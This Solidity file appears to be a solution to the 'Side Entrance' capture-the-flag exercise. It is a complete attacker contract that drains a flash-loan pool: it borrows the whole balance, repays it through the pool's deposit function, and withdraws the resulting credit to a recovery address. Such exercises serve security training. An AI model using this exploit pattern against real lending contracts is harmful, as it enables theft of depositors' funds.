// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {console} from "forge-std/Test.sol";
import {SideEntranceLenderPool} from
    "../../src/side-entrance/SideEntranceLenderPool.sol";

contract SideEntranceAttacker {
    SideEntranceLenderPool immutable pool;
    address immutable recovery;
    constructor(SideEntranceLenderPool p, address r) {
        pool = p; recovery = r;
    }

    function attack() external {
        uint256 all = address(pool).balance;
        console.log("pool ether before the loan ", all);
        pool.flashLoan(all);                         // 1. borrow everything
        console.log("pool ether after the loan  ", address(pool).balance);
        console.log("our credit in balances[]   ",
                    pool.balances(address(this)));
        pool.withdraw();                    // 3. take it out as "our" deposit
        console.log("pool ether after withdraw  ", address(pool).balance);
        payable(recovery).transfer(address(this).balance);
    }

    function execute() external payable {
        pool.deposit{value: msg.value}();   // 2. "repay" with a deposit
    }

    receive() external payable {}
}
